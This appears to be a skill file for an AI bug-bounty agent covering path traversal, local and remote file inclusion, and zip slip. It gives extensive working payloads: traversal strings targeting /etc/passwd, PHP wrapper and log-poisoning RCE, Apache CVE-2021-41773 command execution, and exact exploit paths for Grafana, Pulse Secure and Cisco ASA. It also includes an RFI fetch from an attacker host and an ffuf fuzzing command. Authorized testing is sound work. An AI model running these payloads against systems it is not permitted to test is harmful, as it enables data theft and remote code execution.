---
name: path-traversal-lfi-rfi
description: Path traversal and file inclusion testing for local/remote file access and code execution
---

# Path Traversal / LFI / RFI

Improper file path handling and dynamic inclusion enable sensitive file disclosure, config/source leakage, SSRF pivots, and code execution. Treat all user-influenced paths, names, and schemes as untrusted; normalize and bind them to an allowlist or eliminate user control entirely.

## Attack Surface

**Path Traversal**
- Read files outside intended roots via `../`, encoding, normalization gaps
- Write or create files outside intended roots, then evaluate framework-controlled resolution paths separately from direct web access

**Local File Inclusion (LFI)**
- Include server-side files into interpreters/templates

**Remote File Inclusion (RFI)**
- Include remote resources (HTTP/FTP/wrappers) for code execution

**Archive Extraction**
- Zip Slip: write outside target directory upon unzip/untar

**Normalization Mismatches**
- Server/proxy differences (nginx alias/root, upstream decoders)
- OS-specific paths: Windows separators, device names, UNC, NT paths, alternate data streams

## High-Value Targets

**Unix**
- `/etc/passwd`, `/etc/hosts`, application `.env`/`config.yaml`
- SSH keys, cloud creds, service configs/logs

**Windows**
- `C:\Windows\win.ini`, IIS/web.config, programdata configs, application logs

**Application**
- Source code templates and server-side includes
- Secrets in env dumps, framework caches

## Reconnaissance

### Surface Map

- HTTP params: `file`, `path`, `template`, `include`, `page`, `view`, `download`, `export`, `report`, `log`, `dir`, `theme`, `lang`
- Upload and conversion pipelines: image/PDF renderers, thumbnailers, office converters
- Archive extract endpoints and background jobs; imports with ZIP/TAR/GZ/7z
- Server-side template rendering (PHP/Smarty/Twig/Blade), email templates, CMS themes/plugins
- Reverse proxies and static file servers (nginx, CDN) in front of app handlers

### Capability Probes

- Path traversal baseline: `../../etc/hosts` and `C:\Windows\win.ini`
- Encodings: `%2e%2e%2f`, `%252e%252e%252f`, `..%2f`, `..%5c`, and Unicode lookalikes only where a documented conversion layer maps them to path syntax
- Normalization tests: `..../`, `..\\`, `././`, trailing dot/double dot segments; repeated decoding
- Absolute path acceptance: `/etc/passwd`, `C:\Windows\System32\drivers\etc\hosts`
- Server mismatch: `/static/..;/../etc/passwd` ("..;"), encoded slashes (`%2F`), double-decoding via upstream

## Detection Channels

### Direct

- Response body discloses file content (text, binary, base64)
- Error pages echo real paths

### Error-Based

- Exception messages expose canonicalized paths or `include()` warnings with real filesystem locations

### OAST

- For RFI or URL-capable resource loaders, a correlated callback confirms server-side resolution/fetch. It does not by itself prove inclusion or execution; use a separate response or side-effect oracle for that claim.

### Side Effects

- Archive extraction writes files unexpectedly outside target
- Verify with directory listings or follow-up reads

## Key Vulnerabilities

### Path Traversal Bypasses

**Encodings**
- Single/double URL-encoding, mixed case, UTF-16 or Unicode conversion only when present in the stack, and path normalization oddities

**Mixed Separators**
- `/` and `\\` on Windows; `//` and `\\\\` collapse differences across frameworks

**Dot Tricks**
- `....//` (double dot folding), trailing dots (Windows), trailing slashes, appended valid extension

**Absolute Path Injection**
- Bypass joins by supplying a rooted path

**Alias/Root Mismatch**
- nginx alias without trailing slash with nested location allows `../` to escape
- Try `/static/../etc/passwd` and ";" variants (`..;`)

**Upstream vs Backend Decoding**
- Proxies/CDNs decoding `%2f` differently; test double-decoding and encoded dots

### LFI Wrappers and Techniques

**PHP Wrappers**
- `php://filter/convert.base64-encode/resource=index.php` (read source)
- `zip://archive.zip#file.txt`
- `data://text/plain;base64`
- `expect://` (if enabled)

**Log/Session Poisoning**
- Inject PHP/templating payloads into access/error logs or session files then include them

**Upload Temp Names**
- Include temporary upload files before relocation; race with scanners

**Proc — locate the app before reading it**
- `/proc/self/cmdline` (the interpreter and entry script), `/proc/self/cwd/` (the app directory without knowing its path: `/proc/self/cwd/app.py`, `/proc/self/cwd/config/settings.py`), `/proc/self/status` (the uid)
- `/proc/self/environ` holds secrets: confirm it is readable by its length or first variable name, never paste values

**PHP filter chains (LFI without any file write)**
- When a path reaches `include`/`require` and `php://` is allowed, a chain of `convert.iconv.*` filters applied to any existing file (`php://temp` works) generates arbitrary bytes, so the include runs code without log poisoning or uploads. Build the chain in Python (the published technique: one iconv sequence per base64 character). Proof: a chain that emits `<?php echo 6*7;?>` and `42` in the response — **only with program permission**; otherwise report the LFI and name the escalation
- The same filters make a blind oracle (memory-exhaustion error per character) that reads files when the response never shows them: `file_get_contents`/`file()`/`hash_file` sinks become readable

**Legacy Tricks**
- Null-byte (`%00`) truncation in older stacks; path length truncation

### Template Engines

- PHP include/require; Smarty/Twig/Blade with dynamic template names
- Java/JSP/FreeMarker/Velocity; Node.js ejs/handlebars/pug engines
- Seek dynamic template resolution from user input (theme/lang/template)

### RFI Conditions

**Requirements**
- Remote includes (`allow_url_include`/`allow_url_fopen` in PHP)
- Custom fetchers that eval/execute retrieved content
- SSRF-to-exec bridges

**Protocol Handlers**
- http, https, ftp; language-specific stream handlers

**Exploitation**
- Host a minimal payload that proves code execution
- Prefer OAST beacons or deterministic output over heavy shells
- Chain with upload or log poisoning when remote includes are disabled

### Archive Extraction (Zip Slip)

- Files within archives containing `../` or absolute paths escape target extract directory
- Test multiple formats: zip/tar/tgz/7z
- Verify symlink handling and path canonicalization prior to write
- Impact: overwrite config/templates or drop webshells into served directories

**Python extraction filters:** Determine the effective `filter` and `TarFile.extraction_filter` from the installed Python runtime, caller configuration, and matching documentation; verify patch/backport status against current advisories ([documentation](https://docs.python.org/3/library/tarfile.html#extraction-filters)). Filters do not eliminate link-handling bugs: test archive link ordering and post-extraction reads for outside-file disclosure or permission/timestamp changes, separately from content overwrite ([security advisory](https://mail.python.org/archives/list/security-announce@python.org/thread/EFJWGAZJA56AKSBR2WHMHQZO7RRLZPRH/)).

### File Write to Execution

Characterize the write primitive before choosing a payload:

- create vs overwrite vs append; atomic replace vs streamed write
- absolute vs relative path; controllable directory, filename, extension, and bytes
- text encoding, newline conversion, templating, compression, or report generation applied before write
- target process permissions and whether symlinks are followed
- immediate load, hot reload, cache invalidation, restart, scheduled task, or user action required

Then inventory generic execution and influence surfaces:

- view/template search paths and implicit rendering
- module, controller, plugin, package, or class autoload directories
- application bootstrap files and language package initializers
- server/user configuration that changes handler or interpreter behavior
- job definitions, hooks, startup scripts, cron/task inputs, and CI workspace files
- logs, sessions, caches, generated sources, and compiled-template directories later included or evaluated

Do not require the malicious file to be directly web-accessible. An HTTP extension allowlist can block `/path/payload.ext` while an internal view engine, autoloader, or interpreter still opens and executes that file through a clean route. Trace public request filtering and internal file resolution as separate security boundaries.

Test search order with candidate marker files or filesystem traces. Trigger the normal route/action that causes internal resolution. Record whether the framework creates, compiles, caches, or executes the artifact and what reload condition is required.

## Testing Methodology

1. **Inventory file operations** - Downloads, previews, templates, logs, exports/imports, report engines, uploads, archive extractors
2. **Identify input joins** - Path joins (base + user), include/require/template loads, resource fetchers, archive extract destinations
3. **Probe normalization** - Separators, encodings, double-decodes, case, trailing dots/slashes
4. **Compare behaviors** - Web server vs application behavior
5. **Characterize writes** - Determine create/overwrite/append, path and byte control, permissions, and reload/trigger conditions
6. **Map resolvers** - Test template/view search paths, autoloaders, plugins, configs, jobs, and other internal consumers separately from direct file serving
7. **Escalate** - From disclosure (read) to influence (write/extract/include), then to execution through a proven resolver or interpreter

## False Positives

- In-app virtual paths that do not map to filesystem; content comes from safe stores (DB/object storage)
- Canonicalized paths constrained to an allowlist/root after normalization
- Wrappers disabled and includes using constant templates only
- Archive extractors that sanitize paths and enforce destination directories
## Pro Tips

1. Compare content-length/ETag when content is masked; read small canonical files (hosts) to avoid noise
2. Test proxy/CDN and app separately; decoding/normalization order differs, especially for `%2f` and `%2e` encodings
3. For LFI, prefer `php://filter` base64 probes over destructive payloads; enumerate readable logs and sessions
4. Validate extraction code with synthetic archives; include symlinks and deep `../` chains
5. Use minimal PoCs and hard evidence (hashes, paths). Avoid noisy DoS against filesystems
6. When direct execution is blocked, enumerate internal search paths before assuming the write is low impact

## Probe → signal

Parameters named `file`, `path`, `template`, `page`, `lang`, `doc`, `download`,
`attachment`, `include`, `folder`, `img`, and archive/import features.

| Probe | Vulnerable signal |
|---|---|
| `../../../../etc/hostname` (Linux), `..\..\..\windows\win.ini` | file content in the response |
| Depth unknown: repeat `../` up to 10; absolute path `/etc/hostname` | content at some depth |
| Filters: `....//`, `..%2f`, `%2e%2e%2f`, `..%252f`, `..%c0%af`, `..%ef%bc%8f`, `..;/` (Tomcat), `/./`, mixed `..\/` | stripped-once or decoded-later filters bypassed |
| Forced suffix (`.pdf` appended): `%00` (old PHP/Java), path truncation, `?`/`#` in URL-based loaders | suffix neutralised |
| Allowed prefix required: `/var/www/files/../../../etc/hostname`, `files/....//....//etc/hostname` | prefix check only |
| PHP wrappers: `php://filter/convert.base64-encode/resource=index.php`, `data://`, `expect://`, `phar://` | source disclosure / code execution |
| Remote include (RFI): `http://<your-host>/x.txt` | your file fetched/included (check `allow_url_include`) |
| Log/session poisoning (LFI → RCE): inject PHP into a log/session, include it | execution — **only with permission**; otherwise stop at LFI |
| Write variants: upload/extract/export with `../` in the name | file written outside the intended dir |

Wordlist: `/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt` via `ffuf -w ... -u 'https://t/download?file=FUZZ' -mr 'root:|\[fonts\]'`.

## Real-world patterns

`search_disclosed_reports(query="arbitrary file read <feature>", vuln_class="path_traversal")`:

- GitLab #827052, #1439593, #1132378 — arbitrary file read through uploads, bulk imports and project import ($16k–$29k).
- HackerOne #1858574 — ImageMagick CVE-2022-44268 arbitrary file leak.
- Mozilla #2995025 — VPN client RCE via file write and path traversal.
- PortSwigger #2424815 — path traversal in `/cms/audioitems`.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Archives in imports.** Symlinks inside imported tar/zip archives (not removed on extraction) read arbitrary files — $29k.
- **Reference rewriting.** Features that copy referenced uploads when moving or duplicating an object (`/uploads/<secret>/<file>` with `../` in the file part).
- **Validators reading paths.** Schema validators and parsers that resolve `$ref`/include paths from user input.
- **Package registries and file names.** Package names and versions used as path segments; combine a constrained write with a race to escalate.
- **Desktop and CLI clients.** Clients that download remote files to temp paths built from server-supplied names.

## Proof standard (Baz)

- Read a harmless file (`/etc/hostname`, `/etc/passwd`, `C:\Windows\win.ini`); for impact, read **one** application file that shows sensitivity (config with secrets masked) — `exploitation/post_exploitation` file-read rules.
- `evidence_steps` http step with `expect` on file content (`root:x:0:0`), next to an in-root control request on the same endpoint.
- LFI: `php://filter` base64 of a source file. RFI: the OAST fetch. Zip slip / file write: a marker file written and read back, plus whether a normal resolver loads it (cache/reload conditions).

## Triage reality

- Rejected: traversal confined to a public static directory, reading files already public.
- Paid: arbitrary file read on the server (higher with secrets/source), file write anywhere (often critical), RCE via wrappers/poisoning.
## Tells from disclosed reports
- **File *movement* is where it pays:** moving issues between projects copied `../` paths (GitLab $20k), import pipelines (bulk import `uploads.tar.gz` symlinks, $29k), package registries (NuGet, Maven path), ZIP extraction, attachment download names.
- **Symlinks in archives** are the most reliable win on unpack features.
- **Client-side apps:** download-to-disk with relative names (Keybase, Mozilla VPN `live_reload`), Electron and desktop clients.
- **nginx alias off-by-slash** (`/static../`), mod_rewrite substitution, `%2e%2e%2f` on proxies that decode once.
- **Converters that read local files:** FFmpeg HLS, LibreOffice, wkhtmltopdf `<iframe src=file://>`, XXE.
- **Static-asset routes.** Lichess served `/assets/../build.sbt` and `/assets/../.git/config` straight from the route. Try `../` (raw, `%2e%2e/`, `..%2f`, `..;/`) right after every static prefix: `/assets/`, `/static/`, `/public/`, `/files/`, `/download/`.
- **Cut the forced extension.** The LINE Mac client opened `..%2f..%2fApplications%2fCalculator.app#.zip`; the `#` ended the path before the appended `.zip`. Use `#`, `?`, `%00` (old runtimes) or a trailing `/.` to drop a suffix the server adds.
- **Metadata that later becomes a path.** NuGet package `id`/`version` from the `.nuspec` were used in storage paths (GitLab, $12k); a WordPress media "finalize" step stored a path later passed to file deletion (author → delete any file, critical). Put `../` in names inside uploaded manifests, then trigger the follow-up action (delete, move, publish).
- **Page caches that write to disk.** Rails `actionpack-page_caching` wrote cache files at a path built from the URL, so encoded `.` and `/` wrote outside the cache dir (file write → RCE). Request cacheable URLs with `%2e%2e%2f` in them on Rails and static-cache setups.
- **Mobile clients saving downloads.** A crafted filename in Slack for Android overwrote the app's config files (token disclosure, $3.5k). Send `../../shared_prefs/x.xml`-style names through any file-sharing feature the mobile app downloads.
- **Raw path or it did not happen.** Browsers and curl normalize `/../` before sending, so use `curl --path-as-is` or Burp raw requests; most npm static-server reports (serve, node-static, superstatic, sapper) were only reproducible this way. Also try raw backslashes (`GET /..\..\..\etc\passwd`, ubnt) and `..%5c` on Windows hosts.
- **Count the decodes.** Servers decode a different number of times: sapper dev took `%2e%2e`, prod needed `%252e%252e` (polka decodes twice); Algolia behind Cloudflare took `/static/..%252f`; Informatica help `/topic/.../images/..%252f`; GWT `/gwtmain//..%252f..`. Total.js blocked `%2e` but not `%2E`. Try single, double and upper-case percent forms.
- **Non-recursive strippers and sibling-prefix checks.** `..././` and `....//` beat a single replace; `//etc/passwd` and `/cms/audioitems//etc/shadow` (double slash after the route prefix) beat joins that only strip one slash (PortSwigger). `startsWith`/`HasPrefix` checks on a directory without trailing slash admit siblings (`/var/lib` vs `/var/library`, `out` vs `out_pwn`, Django, RubyGems, protodump); Android `startsWith("/data/data/")` fell to `/data/user/0/` (Nextcloud).
- **Validate-then-normalize order.** If a check runs before `\` to `/` conversion or URL decode, `dir\..\..\x` slips through (Nextcloud getFullPath). On Windows try drive-relative `c:../../../x` (Kibana CVE-2021-22151 bypass, Koa resolve-path `C:../`).
- **Keep the required prefix.** When a handler wants a path under a fixed folder, `download.php?filePathDownload=data_products/../../../etc/passwd` passes where bare `../` hits 403. If `passwd` is WAF-blocked, read `/etc/hosts` or `/proc/self/...` and say why.
- **Cut the forced suffix with a delimiter.** Liferay `editor.jsp?editorImpl=../../../WEB-INF/web.xml?` (trailing `?`); Oracle EBS `bispgraph.jsp%0D%0A.js?ifn=passwd&ifl=/etc/` (CRLF plus fake `.js` to pass an auth filter, DoD $500); AEM `querybuilder.json.css?path=/home&p.hits=full&p.limit=-1` (`.css` slips the dispatcher; GSA). Even a forced `.md` suffix still paid $300 (GSA) when it read out-of-webroot docs.
- **Servlet and Java quirks.** Tomcat/Jira `/s/x/_/;/WEB-INF/web.xml` and `..;/` (Atlassian CVE-2021-26085/26086); Spring MVC view name from a request param (`nextPageName=..%2f..%2fWEB-INF%2fweb.xml`); Spring Web Flow CVE-2018-1271 (`/blaze/` win.ini, Sony); Jolokia MBean args use `!` as a path separator (`compilerDirectivesAdd/!/etc!/passwd`, DoD).
- **Appliances with signature paths (VPN/ASA/Pulse/vCenter).** Cisco ASA `/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua&default-language&lang=../`, `/+CSCOT+/oem-customization?...&name=%2bCSCOE%2b/portal_inc.lua`, `/+CSCOU+/../+CSCOE+/files/file_list.json?path=/sessions`, and a `Cookie: token=../+CSCOU+/csco_logo.gif` file delete; Pulse Secure `/dana-na/../dana/html5acc/guacamole/../../../../../../etc/passwd?/dana/html5acc/guacamole/` (the trailing legit-looking path satisfies the pre-auth route; the file read leaked plaintext creds, then RCE); vCenter `/eam/vib?id=/etc/passwd`. ASA/Pulse appear ~10x, mostly VDP with no bounty, so check scope first.
- **Apache 2.4.49/2.4.50 (CVE-2021-41773/42013).** `/cgi-bin/.%2e/.%2e/etc/passwd`, then `%%32%65%%32%65`, `.%%32%65`, `.%2%65` variants for 2.4.50; with `mod_cgi`, POST body `echo;id` to `/cgi-bin/.%2e/.%2e/bin/sh` gives RCE. nginx off-by-slash: `location /x {alias /dir/;}` reads `/x../.bashrc` (nodejs.org, `/metrics../`, $1.2k).
- **Proxy-path traversal into an upstream.** Shopify App Proxy `/apps/ss/b.php/../../` escaped the proxy prefix on the upstream; Starbucks reached internal APIs via an authenticated proxy path. Put `../` after the proxy/app prefix and see which backend answers; mobile app traffic often reveals such APIs (Starbucks KR).
- **Identifiers used in storage keys.** GitLab CI cache key `../1/cache` read and poisoned other projects' caches ($2k #301432); Unikrn S3 avatar filename `test../../../../test.jpg` escaped the per-user prefix and overwrote others; Shopify `attachment[filepath]=b.png/../../../../files/<shop>/<id>/a.png` read another shop's S3 object ($1.5k); ML API `version`/`trained_at` `v1/../../..` made `from_pretrained` load an attacker path (model loading is often pickle RCE, HackerOne). Fuzz every ID, key, version and filename that later forms a storage path, not just `file=`.
- **Two-step "upload then crop/finalize/delete".** The traversal is in the follow-up request, not the upload: BuddyPress `bp_avatar_set original_file=.../avatars/2/../../../../wp-config.php`, WordPress `editattachment thumb=../../../../wp-config.php` and media finalize `sub_sizes[].file` (#3931777 delete; #3931771 same field gave stored XSS in wp-admin). Deleting `wp-config.php` forces the installer, so it becomes takeover. ImpressCMS `image_temp=../../../mainfile.php`: the file is first copied into the served logos dir, so a delete primitive doubles as a read.
- **Delete-primitive impact ladder.** Deletable `wp-config.php`, `.htaccess`, lock files or an installer guard file turn deletion into takeover; check what the app does when each is missing.
- **Write primitives that landed RCE.** Nextcloud Extract app zip slip over `apps/files/App.php`; Rails ActiveStorage Disk service with a known `secret_key_base` forges a key `../config/master.key` or writes an `.erb` view (#2334455); WordPress admin `upload_path` option via `wp_mkdir_p`; express-cart admin upload `path` overwriting `app.js`; MariaDB client `dlopen` of a server-chosen plugin path; mbstream archive to `/etc/cron.d`; UniFi Video firmware `version` field with `..\` and config-restore zip slip; Concrete CMS `bFilename=../../application/files/.../x.png` including an uploaded PNG that contains PHP (LFI plus upload); Nextcloud `datadirectory` inside webroot (uploaded `.php` reachable under `/data/<user>/files/`).
- **Write as argument injection.** Phabricator passed `commit=--output=/tmp/x` into a git command: a flag that writes a file is a write primitive even with no `../` in sight. Same for `-o`/`--output`/`--log` flags on any wrapped CLI.
- **Symlink sequencing in archives.** RubyGems extracted entry `link -> /tmp` then `link/HACKED` (#270072) and ran `rm_rf` before the symlink check (#317321); gem metadata `name: ../` replaced another gem's bin; Discourse backup restore tar symlink read files ($512). Put the symlink first and the file-through-the-link second, in the same archive. Also check denylists for what an archive export emits: Weblate's ZIP download included `.svn`/`.bzr` VCS metadata.
- **Archive fields that reference files.** Semrush Ad Builder: besides zip slip, a `data.csv` Image column with `../` paths was resolved and the error message (`mkdir ... not a directory`) leaked the server path to aim the next try. Read error text for the resolved base path.
- **Client apps fed by a malicious server or peer.** Evernote Android: renaming an attachment to `../../../lib-1/libjnigraphics.so` made the app write a native library, then load it (RCE, 2 clicks); Basecamp Android deep link `?filename=/../../sdcard/Download/x` exported private data; LINE Keep zip slip into the app private dir; Nextcloud desktop client trusted a PROPFIND `href` of `../.bash_profile`; ownCloud/Nextcloud Android `ReceiveExternalFiles` accepted a `file://` internal STREAM; Burp's crawler honoured `<input type=file accept="../../Startup/x.bat">` ($5k). Test any client that writes a name given by the server, `Content-Disposition`, or a link.
- **Server-side route confusion.** Express/Rails handlers that `require`/render by param: Node `/plugins/.%2Fpackage.json` returned JSON and loaded `.js` (unintended `require(req.params.id)`); a SPA route like `#/viewer/..%2f..%2fetc/passwd` forwards the segment to an API that does the join. Check the API call the client route makes, not only the page.
- **Authenticated-low-role file read.** WooCommerce shop manager could set a downloadable product's file path to any server file and download it; admin features (themes, export, report templates, `file://` in TinyMCE `_template`, Confluence CVE-2019-3396 `/rest/tinymce/1/macro/preview`) often escape roots. Do not skip admin-only surfaces when the account is low-priv but not anonymous.
- **Static dirs that ship secrets.** Grafana CVE-2021-43798 `/public/plugins/<id>/..%2f..%2f..%2f..%2fetc/passwd` (any installed plugin id, e.g. `alertlist`; needs `--path-as-is`); Rocket.Chat `/custom-sounds/../` unauthenticated when storage is FileSystem; Sprockets CVE-2018-3760 `/assets/file:%2f%2f/...` on Rails production with the asset pipeline live.
- **Hardlinks in tar archives.** node-tar followed a hardlink entry and then a regular file of the same name, overwriting an arbitrary file (#344595); adm-zip's zip-slip wrote outside the target directory (#362118). Test archive entries of type hardlink and symlink as well as `../` names.
- **Usernames that are path components.** A Nextcloud user named `.` made the user directory the data root, so deleting that user wiped the whole data directory (#220385). Register usernames, project names and share names like `.`, `..` and `a/b` and watch what deletion or rename does.
- **Scope signals from triage.** curl/libcurl `file://`, config `@file` and `-O -J` Content-Disposition reports were rejected as by-design (many AI-written); confined writes under a fixed root (jitsi multer `originalname` through `path.join`, $100) pay low; reading the app's own README or public docs pays little. Lead with out-of-root reads of secrets and any write that reaches an interpreter.
